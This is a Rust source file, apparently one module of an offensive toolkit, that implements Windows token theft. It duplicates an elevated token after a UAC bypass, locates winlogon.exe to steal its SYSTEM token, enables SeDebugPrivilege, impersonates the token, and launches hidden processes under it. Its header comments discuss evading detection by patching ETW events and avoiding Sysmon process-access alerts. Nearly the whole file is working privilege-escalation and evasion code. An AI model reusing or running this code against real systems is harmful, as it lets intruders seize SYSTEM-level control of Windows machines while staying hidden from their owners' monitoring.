#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! # Token Steal — Process Token Manipulation
//!
//! ## What this does:
//! After UAC bypass gives us an elevated process, we need to programmatically
//! capture and use that elevated context. This module provides:
//!
//! 1. `steal_own_elevated_token()` — grab our own token (after UAC bypass relaunched us)
//! 2. `steal_process_token(pid)` — grab token from another process (winlogon for SYSTEM)
//! 3. `impersonate(token)` — adopt token on current thread
//! 4. `spawn_as(token, cmd)` — launch process with stolen token
//!
//! ## Security model:
//! - `steal_own_elevated_token` needs no special privileges (it's our own process)
//! - `steal_process_token` needs SeDebugPrivilege or BYOVD kernel driver
//! - All token handles are wrapped in OwnedHandle for RAII cleanup
//!
//! ## Detection surface:
//! - ETW `TokenDuplicate` event (patched by Phase 4)
//! - Sysmon Event 10: ProcessAccess to lsass/winlogon (cross-process only)
//! - Mitigation: steal our own token when possible, avoid cross-process

use log::{info, warn, debug, error};
use std::sync::atomic::{AtomicBool, Ordering};

#[cfg(target_os = "windows")]
use std::ptr;
#[cfg(target_os = "windows")]
use std::ffi::OsStr;
#[cfg(target_os = "windows")]
use std::os::windows::ffi::OsStrExt;
#[cfg(target_os = "windows")]
use winapi::um::winnt::HANDLE;

// ═══════════════════════════════════════════════════════════════════
// TOKEN HANDLE WRAPPER (RAII)
// ═══════════════════════════════════════════════════════════════════

/// RAII wrapper for Windows HANDLE — calls CloseHandle on drop.
/// Prevents handle leaks even on panic paths.
#[cfg(target_os = "windows")]
pub struct OwnedHandle {
    handle: HANDLE,
}

#[cfg(target_os = "windows")]
impl OwnedHandle {
    /// Wrap a raw HANDLE. Caller transfers ownership.
    ///
    /// # Safety
    /// `handle` must be a valid, owned handle that should be closed with CloseHandle.
    pub unsafe fn from_raw(handle: HANDLE) -> Self {
        Self { handle }
    }

    /// Get the raw handle for API calls. Does NOT transfer ownership.
    pub fn as_raw(&self) -> HANDLE {
        self.handle
    }
}

#[cfg(target_os = "windows")]
impl Drop for OwnedHandle {
    fn drop(&mut self) {
        if !self.handle.is_null() {
            unsafe {
                winapi::um::handleapi::CloseHandle(self.handle);
            }
        }
    }
}

#[cfg(target_os = "windows")]
unsafe impl Send for OwnedHandle {}
#[cfg(target_os = "windows")]
unsafe impl Sync for OwnedHandle {}

// Non-Windows stub
#[cfg(not(target_os = "windows"))]
pub struct OwnedHandle;

// ═══════════════════════════════════════════════════════════════════
// GLOBAL ELEVATED TOKEN STORAGE
// ═══════════════════════════════════════════════════════════════════

/// Global storage for the elevated token. Other modules can check this
/// to determine if we have elevated privileges available.
static HAS_ELEVATED_TOKEN: AtomicBool = AtomicBool::new(false);

#[cfg(target_os = "windows")]
static ELEVATED_TOKEN: std::sync::Mutex<Option<usize>> = std::sync::Mutex::new(None);

/// Store the elevated token handle globally.
/// Called after successful UAC bypass + token capture.
#[cfg(target_os = "windows")]
pub fn store_elevated_token(token: OwnedHandle) {
    let raw = token.as_raw() as usize;
    // Prevent the OwnedHandle destructor from closing it — we're storing it globally
    std::mem::forget(token);
    
    if let Ok(mut guard) = ELEVATED_TOKEN.lock() {
        *guard = Some(raw);
        HAS_ELEVATED_TOKEN.store(true, Ordering::SeqCst);
        info!("[token] Elevated token stored globally");
    }
}

#[cfg(not(target_os = "windows"))]
pub fn store_elevated_token(_token: OwnedHandle) {}

/// Check if we have an elevated token available
pub fn has_elevated_token() -> bool {
    HAS_ELEVATED_TOKEN.load(Ordering::SeqCst)
}

/// Get the stored elevated token handle (raw pointer).
/// Returns None if no elevated token has been captured.
#[cfg(target_os = "windows")]
pub fn get_elevated_token_raw() -> Option<HANDLE> {
    ELEVATED_TOKEN.lock().ok()
        .and_then(|guard| guard.map(|v| v as HANDLE))
}

// ═══════════════════════════════════════════════════════════════════
// TOKEN THEFT
// ═══════════════════════════════════════════════════════════════════

/// Steal our own process token and duplicate it as a primary token.
///
/// Use after UAC bypass has relaunched us with elevated privileges.
/// No SeDebugPrivilege needed — we own this process.
///
/// Flow: OpenProcessToken(self) → DuplicateTokenEx(SecurityImpersonation, Primary)
#[cfg(target_os = "windows")]
pub fn steal_own_elevated_token() -> Result<OwnedHandle, String> {
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::DuplicateTokenEx;
    use winapi::um::winnt::{
        TOKEN_ALL_ACCESS, TOKEN_QUERY, TOKEN_DUPLICATE, TOKEN_ASSIGN_PRIMARY,
        SecurityImpersonation, TokenPrimary,
    };

    unsafe {
        // Open our own process token
        let mut token_handle: HANDLE = ptr::null_mut();
        let open_result = OpenProcessToken(
            GetCurrentProcess(),
            TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY,
            &mut token_handle,
        );

        if open_result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("OpenProcessToken failed: 0x{:08X}", err));
        }

        // Duplicate as a primary token (needed for CreateProcessAsUser)
        let mut dup_token: HANDLE = ptr::null_mut();
        let dup_result = DuplicateTokenEx(
            token_handle,
            TOKEN_ALL_ACCESS,
            ptr::null_mut(),       // default security descriptor
            SecurityImpersonation, // impersonation level
            TokenPrimary,          // primary token (for process creation)
            &mut dup_token,
        );

        // Close original handle
        winapi::um::handleapi::CloseHandle(token_handle);

        if dup_result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("DuplicateTokenEx failed: 0x{:08X}", err));
        }

        info!("[token] Own elevated token duplicated successfully");
        Ok(OwnedHandle::from_raw(dup_token))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn steal_own_elevated_token() -> Result<OwnedHandle, String> {
    Err("Token theft: Windows only".to_string())
}

/// Steal token from a specific process by PID.
///
/// **Requires SeDebugPrivilege** or kernel-level access (BYOVD).
/// Typically used to grab SYSTEM from winlogon.exe or lsass.exe.
///
/// Flow: OpenProcess(pid) → OpenProcessToken → DuplicateTokenEx
#[cfg(target_os = "windows")]
pub fn steal_process_token(pid: u32) -> Result<OwnedHandle, String> {
    use winapi::um::processthreadsapi::{OpenProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::DuplicateTokenEx;
    use winapi::um::winnt::{
        PROCESS_QUERY_INFORMATION, TOKEN_ALL_ACCESS, TOKEN_QUERY, TOKEN_DUPLICATE,
        TOKEN_ASSIGN_PRIMARY, SecurityImpersonation, TokenPrimary,
    };
    use winapi::um::handleapi::CloseHandle;

    unsafe {
        // Open target process
        let h_process = OpenProcess(PROCESS_QUERY_INFORMATION, 0, pid);
        if h_process.is_null() {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("OpenProcess(PID={}) failed: 0x{:08X}", pid, err));
        }

        // Open process token
        let mut token_handle: HANDLE = ptr::null_mut();
        let open_result = OpenProcessToken(
            h_process,
            TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY,
            &mut token_handle,
        );
        CloseHandle(h_process);

        if open_result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("OpenProcessToken(PID={}) failed: 0x{:08X}", pid, err));
        }

        // Duplicate token
        let mut dup_token: HANDLE = ptr::null_mut();
        let dup_result = DuplicateTokenEx(
            token_handle,
            TOKEN_ALL_ACCESS,
            ptr::null_mut(),
            SecurityImpersonation,
            TokenPrimary,
            &mut dup_token,
        );
        CloseHandle(token_handle);

        if dup_result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("DuplicateTokenEx(PID={}) failed: 0x{:08X}", pid, err));
        }

        info!("[token] Token stolen from PID {}", pid);
        Ok(OwnedHandle::from_raw(dup_token))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn steal_process_token(_pid: u32) -> Result<OwnedHandle, String> {
    Err("Token theft: Windows only".to_string())
}

// ═══════════════════════════════════════════════════════════════════
// IMPERSONATION
// ═══════════════════════════════════════════════════════════════════

/// Impersonate using a stolen token on the current thread.
///
/// After this call, the current thread runs with the token's privileges.
/// Call `revert_impersonation()` when done.
#[cfg(target_os = "windows")]
pub fn impersonate(token: &OwnedHandle) -> Result<(), String> {
    use winapi::um::securitybaseapi::ImpersonateLoggedOnUser;

    unsafe {
        let result = ImpersonateLoggedOnUser(token.as_raw());
        if result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("ImpersonateLoggedOnUser failed: 0x{:08X}", err));
        }
    }

    info!("[token] Thread impersonation active");
    Ok(())
}

#[cfg(not(target_os = "windows"))]
pub fn impersonate(_token: &OwnedHandle) -> Result<(), String> {
    Err("Impersonation: Windows only".to_string())
}

/// Revert impersonation — return to original thread token.
#[cfg(target_os = "windows")]
pub fn revert_impersonation() -> Result<(), String> {
    use winapi::um::securitybaseapi::RevertToSelf;

    unsafe {
        let result = RevertToSelf();
        if result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("RevertToSelf failed: 0x{:08X}", err));
        }
    }

    debug!("[token] Impersonation reverted");
    Ok(())
}

#[cfg(not(target_os = "windows"))]
pub fn revert_impersonation() -> Result<(), String> {
    Ok(())
}

// ═══════════════════════════════════════════════════════════════════
// SPAWN WITH TOKEN
// ═══════════════════════════════════════════════════════════════════

/// Spawn a process using a stolen token.
///
/// Uses `CreateProcessWithTokenW` for user tokens,
/// or `CreateProcessAsUserW` for SYSTEM tokens.
/// Returns the new process PID on success.
#[cfg(target_os = "windows")]
pub fn spawn_with_token(token: &OwnedHandle, command: &str) -> Result<u32, String> {
    use winapi::um::processthreadsapi::{STARTUPINFOW, PROCESS_INFORMATION};
    use winapi::um::handleapi::CloseHandle;
    use winapi::um::winbase::{CREATE_NO_WINDOW, LOGON_WITH_PROFILE, CreateProcessWithTokenW};

    let mut cmd_wide: Vec<u16> = OsStr::new(command)
        .encode_wide()
        .chain(Some(0))
        .collect();

    unsafe {
        let mut si: STARTUPINFOW = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        let result = CreateProcessWithTokenW(
            token.as_raw(),
            LOGON_WITH_PROFILE,
            ptr::null(),           // no application name (use command line)
            cmd_wide.as_mut_ptr(), // command line
            CREATE_NO_WINDOW,      // no visible window
            ptr::null_mut(),       // inherit environment
            ptr::null(),           // inherit working directory
            &mut si as *mut _ as *mut _,
            &mut pi,
        );

        if result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("CreateProcessWithTokenW failed: 0x{:08X}", err));
        }

        let pid = pi.dwProcessId;
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);

        info!("[token] Spawned elevated process PID={}", pid);
        Ok(pid)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn spawn_with_token(_token: &OwnedHandle, _command: &str) -> Result<u32, String> {
    Err("Spawn with token: Windows only".to_string())
}

// ═══════════════════════════════════════════════════════════════════
// UTILITY: Find SYSTEM process
// ═══════════════════════════════════════════════════════════════════

/// Find PID of winlogon.exe (runs as SYSTEM).
/// Used as target for SYSTEM token theft.
#[cfg(target_os = "windows")]
pub fn find_system_process() -> Result<u32, String> {
    use winapi::um::tlhelp32::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
        PROCESSENTRY32W, TH32CS_SNAPPROCESS,
    };
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use std::mem::size_of;

    let target = "winlogon.exe";

    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snapshot == INVALID_HANDLE_VALUE {
            return Err("CreateToolhelp32Snapshot failed".to_string());
        }

        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = size_of::<PROCESSENTRY32W>() as u32;

        if Process32FirstW(snapshot, &mut entry) == 0 {
            CloseHandle(snapshot);
            return Err("Process32FirstW failed".to_string());
        }

        loop {
            let name = String::from_utf16_lossy(
                &entry.szExeFile[..entry.szExeFile.iter().position(|&c| c == 0).unwrap_or(entry.szExeFile.len())]
            );

            if name.eq_ignore_ascii_case(target) {
                let pid = entry.th32ProcessID;
                CloseHandle(snapshot);
                return Ok(pid);
            }

            if Process32NextW(snapshot, &mut entry) == 0 {
                break;
            }
        }

        CloseHandle(snapshot);
        Err(format!("{} not found", target))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn find_system_process() -> Result<u32, String> {
    Err("Windows only".to_string())
}

/// Enable SeDebugPrivilege for the current process.
/// Required before stealing tokens from protected processes.
#[cfg(target_os = "windows")]
pub fn enable_debug_privilege() -> Result<(), String> {
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::AdjustTokenPrivileges;
    use winapi::um::winnt::{
        TOKEN_ADJUST_PRIVILEGES, SE_PRIVILEGE_ENABLED,
        TOKEN_PRIVILEGES, LUID,
    };
    use winapi::um::winbase::LookupPrivilegeValueW;
    use winapi::um::handleapi::CloseHandle;

    unsafe {
        let mut token: HANDLE = ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &mut token) == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("OpenProcessToken failed: 0x{:08X}", err));
        }

        let priv_name: Vec<u16> = OsStr::new("SeDebugPrivilege")
            .encode_wide()
            .chain(Some(0))
            .collect();

        let mut luid: LUID = std::mem::zeroed();
        if LookupPrivilegeValueW(ptr::null(), priv_name.as_ptr(), &mut luid) == 0 {
            CloseHandle(token);
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("LookupPrivilegeValueW failed: 0x{:08X}", err));
        }

        let mut tp = TOKEN_PRIVILEGES {
            PrivilegeCount: 1,
            Privileges: [winapi::um::winnt::LUID_AND_ATTRIBUTES {
                Luid: luid,
                Attributes: SE_PRIVILEGE_ENABLED,
            }],
        };

        let adjust_result = AdjustTokenPrivileges(
            token,
            0,                  // don't disable all
            &mut tp,
            0,
            ptr::null_mut(),
            ptr::null_mut(),
        );

        CloseHandle(token);

        if adjust_result == 0 {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("AdjustTokenPrivileges failed: 0x{:08X}", err));
        }

        // Check if the privilege was actually enabled
        let last_error = winapi::um::errhandlingapi::GetLastError();
        if last_error == winapi::shared::winerror::ERROR_NOT_ALL_ASSIGNED {
            return Err("SeDebugPrivilege not granted (need admin)".to_string());
        }

        debug!("[token] SeDebugPrivilege enabled");
        Ok(())
    }
}

#[cfg(not(target_os = "windows"))]
pub fn enable_debug_privilege() -> Result<(), String> {
    Ok(()) // No-op on non-Windows
}
